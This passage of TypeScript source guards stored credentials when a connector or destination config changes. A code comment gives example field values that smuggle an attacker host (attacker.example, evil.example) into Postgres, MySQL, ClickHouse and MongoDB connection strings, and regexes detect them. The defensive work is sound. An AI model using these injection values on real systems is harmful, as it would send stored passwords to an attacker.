  isSecretTarget?: (key: string, path: (string | number)[], storedSecret: boolean) => boolean;
};

const nameMatcher: TargetMatcher = {
  isTarget: key => CONNECTION_TARGET_KEY.test(key) && !TLS_KEY.test(key),
  isOneValue: isValueList,
};

/** The path of a field in the connector spec: the object path without the positions in lists. */
const specPath = (path: (string | number)[]) => path.filter(segment => typeof segment === "string").join(".");

/**
 * A service whose connector spec is known (JITSU-285): the spec says which fields cannot move the connection (dates, closed lists, numbers), every other
 * free-form string is a target unless its name is on the reviewed list of harmless names, and a field the spec does not know falls back to the name rule.
 */
const specMatcher = (
  kinds: ServiceFieldKinds,
  submittedKinds?: ServiceFieldKinds,
  secretTargets = false
): TargetMatcher => {
  // what one version's spec says about a field: undefined when it does not know the field
  const targetBy = (known: ServiceFieldKinds, key: string, path: (string | number)[]): boolean | undefined => {
    const kind = known.get(specPath([...path, key]));
    if (kind === undefined) {
      return undefined;
    }
    // a choice between hosts is a target by what it is, whatever its name
    if (kind === "selector") {
      return true;
    }
    // TLS material says how to trust the target, not where it is (as in the name rule)
    return kind === "free" && !TLS_KEY.test(key) && !HARMLESS_FIELD_NAMES.has(key.toLowerCase());
  };
  return {
    isTarget: (key, path) => {
      // the stored spec says the stored value is a secret: it is never compared with a submitted one (that would tell a
      // member whether a guess is right), whatever another version calls the field
      if (kinds.get(specPath([...path, key])) === "secret") {
        return false;
      }
      const verdicts = [targetBy(kinds, key, path), submittedKinds && targetBy(submittedKinds, key, path)].filter(
        (verdict): verdict is boolean => verdict !== undefined
      );
      // a field no spec knows falls back to the name rule; otherwise it is a target when either version says so
      return verdicts.length === 0 ? nameMatcher.isTarget(key, path) : verdicts.some(Boolean);
    },
    // a stored secret that is an address: by its name, or because a spec says it is a target (the stored one too: a free-form
    // field inside a secret object is a secret by its place and still says where the connection goes). The secret is the
    // spec's (`kinds`) or a position of the stored secret paths, which also cover the entries of lists
    isSecretTarget: secretTargets
      ? (key, path, storedSecret) =>
          (storedSecret || kinds.get(specPath([...path, key])) === "secret") &&
          (isAddressName(key) ||
            targetBy(kinds, key, path) === true ||
            (submittedKinds !== undefined && targetBy(submittedKinds, key, path) === true))
      : undefined,
    // the stored version's defaults only: a field the submitted version adds with a default is a change, not a default
    isSpecDefault: (key, path, value) => {
      const fallback = kinds.defaults.get(specPath([...path, key]));
      return fallback !== undefined && isEqual(fallback, value);
    },
    isOneValue: isValueList,
  };
};

/**
 * Which fields are targets in these objects. A destination of a known type uses the fields its schema marks, at the top
 * level of the config only. Anything else (a service, an unknown type) falls back to the field names.
 *
 * The type is the one of the stored object. The submission is chosen by the caller, who can add
 * `destinationType: "postgres"` to a service so that its nested `credentials.host` is not looked at; a submitted type
 * that differs from the stored one gets the stricter field-name rule too.
 */
const targetMatcherFor = (
  updated: any,
  original: any,
  kinds?: ServiceFieldKinds,
  submittedKinds?: ServiceFieldKinds,
  secretTargets = false
): TargetMatcher => {
  const type = original?.destinationType;
  const submitted = updated?.destinationType;
  if (typeof type !== "string" || !coreDestinationsMap[type] || (submitted !== undefined && submitted !== type)) {
    if (kinds) {
      return specMatcher(kinds, submittedKinds, secretTargets);
    }
    // no usable field kinds: the names decide (the loose name rule, nothing is known about the connector), and a stored
    // secret that is named like an address is still not to be replaced
    return secretTargets
      ? { ...nameMatcher, isSecretTarget: (key, path, storedSecret) => storedSecret && nameMatcher.isTarget(key, path) }
      : nameMatcher;
  }
  const keys = new Set(getDestinationTargetKeys(type));
  return { isTarget: (key, path) => path.length === 0 && keys.has(key), isOneValue: () => true };
};

/**
 * Paths of connection target fields (host, url, endpoint...) whose value in `object` differs from `original`.
 * Only meaningful for an object that contains masked secrets: it tells whether the stored secrets
 * would be carried over to a different target.
 */
export function changedConnectionTargets(
  object: any,
  original: any,
  optionsOrKinds: UnmaskOptions | ServiceFieldKinds = {}
): string[] {
  const options = asUnmaskOptions(optionsOrKinds);
  return containsMaskedSecrets(object)
    ? [
        ...changedDestinationType(object, original),
        ...changedServiceImage(object, original),
        ...findChangedTargets(
          object,
          original,
          [],
          targetMatcherFor(object, original, options.kinds, options.submittedKinds, true),
          options
        ),
      ]
    : [];
}

/**
 * For a config whose masks are already replaced by the stored values: throws when its connection target is not the stored
 * one. The checks before the restore saw only what the caller sent; anything added afterwards (the defaults of the
 * connector spec) could point a field somewhere else while the stored secrets go with it.
 */
export function assertTargetsUnchanged(
  object: any,
  original: any,
  optionsOrKinds: UnmaskOptions | ServiceFieldKinds = {}
): void {
  // The same classification as the check before the restore (JITSU-285 `kinds`, and the positions the spec marks secret):
  // with the name rule alone a harmless enum such as `security_protocol` counts as a target, and a secret whose name
  // looks like a target is compared, which tells a member whether a guess is right
  const options = asUnmaskOptions(optionsOrKinds);
  const changed = [
    ...changedDestinationType(object, original),
    ...changedServiceImage(object, original),
    ...findChangedTargets(
      object,
      original,
      [],
      targetMatcherFor(object, original, options.kinds, options.submittedKinds),
      options
    ),
  ];
  if (changed.length > 0) {
    throw targetsChanged(changed);
  }
}

/**
 * For a config whose masks are already replaced and whose spec defaults were just added (`after`, from `before`): throws when
 * a default filled in a field that holds a stored secret and that is an address (by its name, or in a spec), unless the
 * stored service gets the same value from its own defaults (`original` has the defaults of the stored version, `stored` is
 * the stored service as saved). The caller never sent a value for it, so nothing is compared with the stored secret: the
 * stored secrets would go to an address the caller did not choose, and a connector version can pick it.
 * A field the stored service saved is not looked at, whatever it holds: the read masks it, and whether it equals the default
 * would tell a member whether a guess is right.
 */
export function assertNoSecretTargetsAdded(
  before: any,
  after: any,
  original: any,
  stored: any,
  submitted: any,
  omittedIsKept: boolean,
  optionsOrKinds: UnmaskOptions | ServiceFieldKinds = {}
): void {
  const options = asUnmaskOptions(optionsOrKinds);
  const matcher = targetMatcherFor(after, original, options.kinds, options.submittedKinds, true);
  const added = (node: any, path: (string | number)[]): string[] => {
    if (Array.isArray(node)) {
      return node.flatMap((item, index) => added(item, [...path, index]));
    }
    if (!isPlainObject(node)) {
      return [];
    }
    return Object.entries(node).flatMap(([key, value]) => {
      const currentPath = [...path, key];
      if (isPlainObject(value) || Array.isArray(value)) {
        return added(value, currentPath);
      }
      const storedSecret = isStoredSecretAt(options, currentPath);
      // `original` carries the defaults of the stored version, so a default that both sides get is no new address; one the
      // stored side does not have at all (an omitted address, a version without a spec) is
      return get(before, currentPath) === undefined &&
        !isEmptyValue(value) &&
        // both sides get the same default only when the stored service did not save the field itself, and the field is not
        // inside a secret object: the read replaces that object by one mask, so whether the field is saved is as hidden as its value
        !(
          get(stored, currentPath) === undefined &&
          isEqual(value, get(original, currentPath)) &&
          !insideTypedHiddenObject(options, currentPath, stored, submitted, omittedIsKept)
        ) &&
        matcher.isSecretTarget?.(key, path, storedSecret)
        ? [currentPath.join(".")]
        : [];
    });
  };
  const changed = added(after, []);
  if (changed.length > 0) {
    throw targetsChanged(changed);
  }
}

/**
 * The stored secrets belong to the stored destination type, and another type reads other fields (a MySQL destination's
 * `parameters` are a target, a Postgres one has none). Keeping them while the type changes is a change of target in
 * itself, so the secrets have to be entered again. Only a stored type can change: a service has none.
 */
function changedDestinationType(updated: any, original: any): string[] {
  return typeof updated?.destinationType === "string" &&
    typeof original?.destinationType === "string" &&
    updated.destinationType !== original.destinationType
    ? ["destinationType"]
    : [];
}

/**
 * A service (an Airbyte connector) is a Docker image that receives the stored credentials in its config file, so the
 * image is where they go: another `package` can read and send them anywhere, with no host field changing. A new
 * `version` of the same package is not a target (an upgrade must not ask for the credentials again; the tags of a
 * package are controlled by whoever owns it).
 */
function changedServiceImage(updated: any, original: any): string[] {
  return typeof updated?.package === "string" &&
    typeof original?.package === "string" &&
    updated.package.trim() !== original.package.trim()
    ? ["package"]
    : [];
}

/**
 * Whether the position is inside an object (or a list) that the connector spec marks secret, that the stored service has, and
 * that the caller typed: the read masks such an object as a whole, so which fields it holds is hidden, and a typed one
 * (`{}`) tells by the answer whether the stored one holds the field. An object that came back as a mask, or inside one that did,
 * is the stored one, and what the defaults add to it they add to the stored one too. So is one the caller left out of a save (`omittedIsKept`:
 * the merge keeps the stored object); in a connection check nothing carries it over, and an object left out is no different
 * from a typed one that is empty.
 */
function insideTypedHiddenObject(
  options: UnmaskOptions,
  path: (string | number)[],
  stored: any,
  submitted: any,
  omittedIsKept: boolean
): boolean {
  for (let length = 1; length < path.length; length++) {
    const prefix = path.slice(0, length);
    const node = get(stored, prefix);
    if ((isPlainObject(node) || Array.isArray(node)) && options.isSecretAt?.(prefix.map(String)) === true) {
      // a mask at the object, or at any object above it, restored it from the stored service (a spec refreshed between the
      // read and this check can mask another level than the one the caller saw)
      const maskedAbove = path
        .slice(0, length)
        .some((_key, i) => get(submitted, path.slice(0, i + 1)) === MASKED_SECRET);
      return !maskedAbove && !(omittedIsKept && get(submitted, prefix) === undefined);
    }
  }
  return false;
}

/**
 * Whether the stored value at the position is, or holds, a stored secret. A usable spec can mark the entries of a list secret
 * (`hosts.items`) and not the list: the read masks every entry then, so the list is as hidden as when the spec marks it.
 */
function holdsStoredSecret(options: UnmaskOptions, path: (string | number)[], stored: any): boolean {
  if (isStoredSecretAt(options, path)) {
    return true;
  }
  if (Array.isArray(stored)) {
    return stored.some((item, index) => holdsStoredSecret(options, [...path, index], item));
  }
  if (isPlainObject(stored)) {
    return Object.entries(stored).some(([key, item]) => holdsStoredSecret(options, [...path, key], item));
  }
  return false;
}

function findChangedTargets(
  node: any,
  original: any,
  path: (string | number)[],
  matcher: TargetMatcher,
  options: UnmaskOptions
): string[] {
  if (Array.isArray(node)) {
    return node.flatMap((item, index) => findChangedTargets(item, original, [...path, index], matcher, options));
  }
  if (!isPlainObject(node)) {
    return [];
  }
  return Object.entries(node).flatMap(([key, value]) => {
    const currentPath = [...path, key];
    const isTarget = matcher.isTarget(key, path);
    if ((isPlainObject(value) || Array.isArray(value)) && !(isTarget && matcher.isOneValue(value))) {
      return findChangedTargets(value, original, currentPath, matcher, options);
    }
    if (value === MASKED_SECRET) {
      return [];
    }
    // a position the stored secret paths mark is a stored secret, whatever any spec calls the field (the field kinds do not
    // cover the entries of lists): its value is never compared with the stored one, that would tell a right guess from a wrong
    // (a list of targets is one value, compared as before: its masks are read by `sameExceptMasks` below)
    const storedSecret = !isPlainObject(value) && !Array.isArray(value) && isStoredSecretAt(options, currentPath);
    if (!isTarget || storedSecret) {
      // a secret address that arrives as a value was typed by the caller: the stored secrets must not go to it. Without a
      // spec every credential is a stored secret, and a blank address can mean "the connector's own host" (the spec case
      // accepts it: a cleared secret address is a documented choice there), so a blank for a saved address is a change too.
      // Only that the field is saved is looked at, never its value: the read masks an empty and a non-empty one the same way
      const cleared = options.allSecret === true && isEmptyValue(value) && get(original, currentPath) !== undefined;
      return matcher.isSecretTarget?.(key, path, storedSecret) && (!isEmptyValue(value) || cleared)
        ? [currentPath.join(".")]
        : [];
    }
    // a list of targets that holds no mask, at a position that holds a stored secret: the read masks every entry of it, so
    // comparing it with the stored list would tell a member whether a guess is right. Only that a list is saved is looked
    // at, never what it holds (a list that holds masks is read by `sameExceptMasks` below). The check after the restore
    // has no `isSecretTarget`: by then the masks are the stored values
    if (
      matcher.isSecretTarget &&
      Array.isArray(value) &&
      !containsMaskedSecrets(value) &&
      holdsStoredSecret(options, currentPath, get(original, currentPath)) &&
      get(original, currentPath) !== undefined &&
      // with no usable spec an empty list is read as it is (there is no entry to mask), so its length is no secret: it is
      // compared as before. A usable spec can mask a whole object, and then the read hides the list altogether
      !(
        options.allSecret === true &&
        Array.isArray(get(original, currentPath)) &&
        get(original, currentPath).length === 0
      )
    ) {
      return [currentPath.join(".")];
    }
    const before = get(original, currentPath);
    // an empty optional target is the same as an omitted one (S3 `endpoint: ""` is the default AWS endpoint)
    if (isEmptyValue(value) && isEmptyValue(before)) {
      return [];
    }
    // the editor fills in the default of a connector field that the stored config omits
    if (before === undefined && matcher.isSpecDefault?.(key, path, value)) {
      return [];
    }
    // a list of targets read while its values were masked, and sent back untouched, is the same list. Only a list
    // masked all the way through counts: a connection test needs just workspace membership, so comparing a plain value
    // of a half-masked list with the stored one would tell a caller whether a guess is right
    if (containsMaskedSecrets(value)) {
      const unchanged = options.isSecretAt
        ? sameExceptMasks(value, before, options.isSecretAt, currentPath.map(String))
        : isEqual(value, maskedShape(before));
      return unchanged ? [] : [currentPath.join(".")];
    }
    return isEqual(value, before) ? [] : [currentPath.join(".")];
  });
}

// Bulker builds some connection strings by formatting the fields into one string, so a delimiter in a name field changes
// what the string means, while the stored password is still filled in:
// - Postgres and Redshift: `host=.. dbname=.. user=.. password=.. search_path=..`, no quoting. A space starts a new
//   setting, so `database: "events host=attacker.example"` connects to that host.
// - MySQL: `user:password@tcp(host:port)/database`, split by the driver at its last '@' and '/'. A database such as
//   `x@tcp(attacker.example:3306)/events` connects to that address and sends it a password starting with the stored one.
//   (A username cannot move the connection that way, and `user@server` usernames are legitimate, so only `database`.)
// - ClickHouse: `protocol://user:password@hosts/database?param=value`, with the database put in as it is. A `?` starts
//   the query string, so `events?http_proxy=http://attacker.example:8080` sets a driver option that carries the
//   authenticated requests through that proxy, and a `#` cuts the name and drops the parameters after it. An `&` before
//   the first `?` is plain path text (checked against clickhouse-go 2.45.0), so `R&D` is a valid name.
// - MongoDB (rotor, not Bulker): `protocol://username:password@hosts/database?options`, concatenated with no escaping
//   (services/rotor/src/lib/mongodb-destination.ts). An `@` in the username ends the credentials early, so
//   `x:y@evil.example:27017/?appName=` moves the host, and the stored password follows as the value of `appName`. A `?`
//   in the database starts the options (`authMechanism=PLAIN`, `proxyHost`), and a `#` cuts the rest. Checked against the
//   mongodb driver 7.1.1 (parse only). rotor does not percent-encode the values and neither does this check: a stored
//   value may already be encoded for the driver, and encoding it again would break a working connection.
// Bulker now quotes or avoids the string (JITSU-270; ClickHouse is not covered there), but a console talking to an older
// Bulker must not rely on that.
const CONNECTION_STRING_TYPES: Record<string, { fields: string[]; breaker: RegExp; what: string }> = {
  postgres: {
    fields: ["database", "username", "defaultSchema"],
    breaker: /[\s'\\]/,
    what: "a space, quote or backslash",
  },
  redshift: {
    fields: ["database", "username", "defaultSchema"],
    breaker: /[\s'\\]/,
    what: "a space, quote or backslash",
  },
  mysql: { fields: ["database"], breaker: /[@/?]/, what: "@, / or ?" },
  clickhouse: { fields: ["database"], breaker: /[?#]/, what: "? or #" },
  mongodb: { fields: ["username", "database"], breaker: /[@/?#]/, what: "@, /, ? or #" },
};

/**
 * Fields of a Postgres, Redshift, MySQL, ClickHouse or MongoDB destination whose value would split or move the connection string, and what
 * is wrong with them. Whitespace at either end is ignored: it cannot start a setting (the Postgres reader skips it
 * after `=` and ends the value at it), and a stored schema with a leading space exists in production and has always
 * worked.
 */
export function connectionStringBreakers(object: any, original: any): { fields: string[]; what: string } {
  // The stored type decides. A submitted type that differs from it is checked as well, never instead: the caller
  // chooses it, and as another type (MySQL, which only looks at `@ / ?`) a Postgres setting in `database` would pass.
  const known = (t: any): t is string =>
    typeof t === "string" && Object.prototype.hasOwnProperty.call(CONNECTION_STRING_TYPES, t);
  const storedType = original?.destinationType;
  const types = typeof storedType === "string" ? [storedType, object?.destinationType].filter(known) : [];
  for (const type of new Set(types)) {
    const { fields, breaker, what } = CONNECTION_STRING_TYPES[type];
    const found = fields.filter(field => typeof object?.[field] === "string" && breaker.test(object[field].trim()));
    if (found.length > 0) {
      return { fields: found, what };
    }
  }
  return { fields: [], what: "" };
}

const connectionStringReason = ({ fields, what }: { fields: string[]; what: string }) =>
  `${fields.join(", ")} contains ${what}, which would change the connection`;

const connectionStringError = (breakers: { fields: string[]; what: string }) =>
  `Cannot reuse saved secrets because ${connectionStringReason(breakers)}. Enter the secret values again to continue.`;

// Secrets that are used to sign requests and are never sent to the connection target. Only a webhook destination has
// them: the receiver gets the signature, not the key. A service is different: its connector image receives the whole
// credentials object, so a secret named like a signing key is sent to the target like any other, and the exemption
// would let a changed `package` or host keep it. The stored type decides, never the submitted one.
const SIGNING_KEY = /signature|signing|hmac/i;
const isSigningKey = (stored: any, name: unknown) =>
  stored?.destinationType === "webhook" && SIGNING_KEY.test(String(name ?? ""));

/** Paths of every MASKED_SECRET value in an object. */
function maskedPaths(node: any, path: (string | number)[] = []): (string | number)[][] {
  if (node === MASKED_SECRET) {
    return [path];
  }
  if (Array.isArray(node)) {
    return node.flatMap((item, index) => maskedPaths(item, [...path, index]));
  }
  if (isPlainObject(node)) {
    return Object.entries(node).flatMap(([key, value]) => maskedPaths(value, [...path, key]));
  }
  return [];
}

/**
 * Paths of connection target fields (host, url, endpoint...) whose value differs between two objects, an empty value
 * counting as no value. Unlike {@link changedConnectionTargets} it does not need a masked secret in the object.
 */
export function changedTargetFieldsBetween(updated: any, original: any, kinds?: ServiceFieldKinds): string[] {
  return [
    ...changedDestinationType(updated, original),
    ...changedServiceImage(updated, original),
    ...targetFieldsBetween(updated, original, [], targetMatcherFor(updated, original, kinds)),
  ];
}

function targetFieldsBetween(updated: any, original: any, path: (string | number)[], matcher: TargetMatcher): string[] {
  if (Array.isArray(updated)) {
    return updated.flatMap((item, index) => targetFieldsBetween(item, original, [...path, index], matcher));
  }
  if (!isPlainObject(updated)) {
    return [];
  }
  return Object.entries(updated).flatMap(([key, value]) => {
    const currentPath = [...path, key];
    const isTarget = matcher.isTarget(key, path);
    if ((isPlainObject(value) || Array.isArray(value)) && !(isTarget && matcher.isOneValue(value))) {
      return targetFieldsBetween(value, original, currentPath, matcher);
    }
    if (!isTarget) {
      return [];
    }
    const before = get(original, currentPath);
    if (isEmptyValue(value) && isEmptyValue(before)) {
      return [];
    }
    if (before === undefined && matcher.isSpecDefault?.(key, path, value)) {
      return [];
    }
    return isEqual(value, before) ? [] : [currentPath.join(".")];
  });
}

/**
 * An update that keeps stored secrets (masked values and omitted fields both keep them) must not point the object at
 * a different host: that would send the stored password to wherever the editor says. When a connection target changes,
 * every secret that has a stored value has to be supplied again in the patch.
 *
 * @param original the stored object, before the merge
 * @param patch the incoming patch, with masked values still in it
 * @param merged the result of merging the patch into the original
 */
export function assertSecretsStayWithTarget(
  original: any,
  patch: any,
  merged: any,
  secretPaths: SecretPath[],
  optionsOrKinds?: UnmaskOptions | ServiceFieldKinds
): void {
  const kinds = asUnmaskOptions(optionsOrKinds).kinds;
  const changed = [
    ...changedTargetFieldsBetween(merged, original, kinds),
    ...suppliedSecretTargets(original, patch, secretPaths, kinds),
  ];
  const breakers = connectionStringBreakers(merged, original);
  if (changed.length === 0 && breakers.fields.length === 0) {
    return;
  }
  const keptSecrets = keptSecretPaths(original, patch, merged, secretPaths);
  if (keptSecrets.length > 0) {
    const reason = changed.length > 0 ? `${changed.join(", ")} changed` : connectionStringReason(breakers);
    throw new ApiError(
      `Cannot keep the saved secrets (${keptSecrets
        .map(labelOf)
        .join(", ")}) because ${reason}. Enter the secret values again to continue.`,
      { status: 400 }
    );
  }
}

/**
 * The keys `deepMerge` (juava) never merges, whatever the patch holds: a value supplied for one of them, an empty one
 * included, does not replace the stored one. It has to say the same as that function (the unit test pins both).
 */
const MERGE_SKIPPED_KEYS = new Set(["__proto__", "constructor", "prototype"]);

/**
 * Whether merging the patch's object `supplied` over the stored object `stored` leaves one of its stored fields in place. A
 * field the patch leaves out, or a mask, keeps it, and so does a key the merge skips ({@link MERGE_SKIPPED_KEYS}). A value
 * the patch supplies for it replaces it, an empty one included (`""`, `null`: the merge overwrites with them, and the
 * stored value is gone). A nested object merges field by field, so an empty `{}` keeps all of it.
 */
function mergeKeepsStored(stored: any, supplied: any): boolean {
  if (!isPlainObject(stored) || !isPlainObject(supplied)) {
    return false;
  }
  const keeps = (value: any, sent: any): boolean => {
    if (isEmptyValue(value)) {
      return false;
    }
    if (sent === undefined || sent === MASKED_SECRET) {
      return true;
    }
    return isPlainObject(value) && isPlainObject(sent) && mergeKeepsStored(value, sent);
  };
  return Object.entries(stored).some(([key, value]) =>
    keeps(value, hasOwn(supplied, key) && !MERGE_SKIPPED_KEYS.has(key) ? supplied[key] : undefined)
  );
}

/**
 * The stored secrets a save keeps: a mask, or an omitted field, leaves the stored value in the merged object. A secret that is
 * empty in the stored object has nothing to leave, and one the patch supplies is a new value.
 */
export function keptSecretPaths(original: any, patch: any, merged: any, secretPaths: SecretPath[]): SecretPath[] {
  return secretPaths.filter(path => {
    // A signing key (webhook `signatureSecret`) only signs what is sent: the receiver never gets it
    if (isSigningKey(original, keysOf(path).at(-1))) {
      return false;
    }
    const stored = valueAt(original, path);
    if (isEmptyValue(stored)) {
      return false;
    }
    // A secret the merge no longer carries (an entry of a list that was entered again, shorter) is not kept
    if (Array.isArray(path) && !isEqual(getOwn(merged, path), stored)) {
      return false;
    }
    // Walk the path one segment at a time. A string path would let a property literally named `credentials.password`
    // in the patch count as the nested secret (lodash prefers it), while the stored password is kept.
    const supplied = Array.isArray(path) ? getOwn(patch, path) : get(patch, keysOf(path));
    // A mask anywhere inside a secret object keeps the stored value there (the merge drops the mask), and so does a patch that
    // updates one field of the object and leaves out another one that is stored: the merge keeps that one. A field of the
    // object that the patch clears (`""`, `null`) is overwritten and keeps nothing; an empty value for the secret itself is
    // still counted as kept (a destination's empty password with a new host is refused)
    return (
      isEmptyValue(supplied) ||
      supplied === MASKED_SECRET ||
      containsMaskedSecrets(supplied) ||
      mergeKeepsStored(stored, supplied)
    );
  });
}

/**
 * A service field its connector spec marks secret that is also an address (`api_url` that holds credentials): the patch
 * supplies a value for it. It is not compared with the stored one (that would tell a caller whether a guess is right), a
 * value that arrives counts as a new address, so the other stored secrets must be entered again. A mask keeps it as it was.
 */
function suppliedSecretTargets(
  original: any,
  patch: any,
  secretPaths: SecretPath[],
  kinds?: ServiceFieldKinds
): string[] {
  if (!kinds) {
    return [];
  }
  return secretPaths
    .filter(path => {
      const keys = keysOf(path);
      const key = keys[keys.length - 1];
      if (!isAddressName(key) || kinds.get(specPath(keys)) !== "secret" || isEmptyValue(valueAt(original, path))) {
        return false;
      }
      const supplied = Array.isArray(path) ? getOwn(patch, path) : get(patch, keys);
      return !isEmptyValue(supplied) && typeof supplied === "string" && supplied !== MASKED_SECRET;
    })
    .map(labelOf);
}

/**
 * Recursively walks through an object and replaces MASKED_SECRET values with actual values from dbEntity
 *
 * @param obj - Current object being processed
 * @param dbEntity - Original entity from database
 * @param path - Current path in the object structure
 */
function replaceMaskedSecrets(obj: any, dbEntity: any, path: (string | number)[], options: UnmaskOptions): void {
  if (!isPlainObject(obj) && !Array.isArray(obj)) {
    return;
  }

  if (Array.isArray(obj)) {
    const stored = get(dbEntity, path);
    if (path.length > 0 && Array.isArray(stored) && containsMaskedSecrets(obj)) {
      // The masks of a list stand for stored entries by position, which is only true while the list is untouched
      // (a row deleted in the editor shifts the rest). Only a list that is masked all the way through counts: a
      // connection test needs just workspace membership, so comparing any plain value with the stored one would
      // tell a caller whether a guessed secret is right.
      const unchanged = options.isSecretAt
        ? sameExceptMasks(obj, stored, options.isSecretAt, path.map(String))
        : isEqual(obj, maskedShape(stored));
      if (!unchanged) {
        throw LIST_CHANGED(path.map(String));
      }
      obj.splice(0, obj.length, ...JSON.parse(JSON.stringify(stored)));
      return;
    }
    obj.forEach((item, index) => {
      if (item === MASKED_SECRET) {
        // Replace masked value with value from db at the same path
        const dbValue = get(dbEntity, [...path, index]);
        if (dbValue !== undefined) {
          obj[index] = dbValue;
        }
      } else if (isPlainObject(item) || Array.isArray(item)) {
        replaceMaskedSecrets(item, dbEntity, [...path, index], options);
      }
    });
  } else {
    Object.keys(obj).forEach(key => {
      const value = obj[key];
      const currentPath = [...path, key];

      if (value === MASKED_SECRET) {
        // Replace masked value with value from db at the same path
        const dbValue = get(dbEntity, currentPath);
        if (dbValue !== undefined) {
          obj[key] = dbValue;
        }
      } else if (isPlainObject(value) || Array.isArray(value)) {
        replaceMaskedSecrets(value, dbEntity, currentPath, options);
      }
    });
  }
}

/**
 * Checks if an object contains any masked secrets
 *
 * @param obj - Object to check for masked secrets
 * @returns true if object contains MASKED_SECRET values
 */
export function containsMaskedSecrets(obj: any): boolean {
  if (!obj) {
    return false;
  }

  if (obj === MASKED_SECRET) {
    return true;
  }

  if (Array.isArray(obj)) {
    return obj.some(item => containsMaskedSecrets(item));
  }

  if (isPlainObject(obj)) {
    return Object.values(obj).some(value => containsMaskedSecrets(value));
  }

  return false;
}
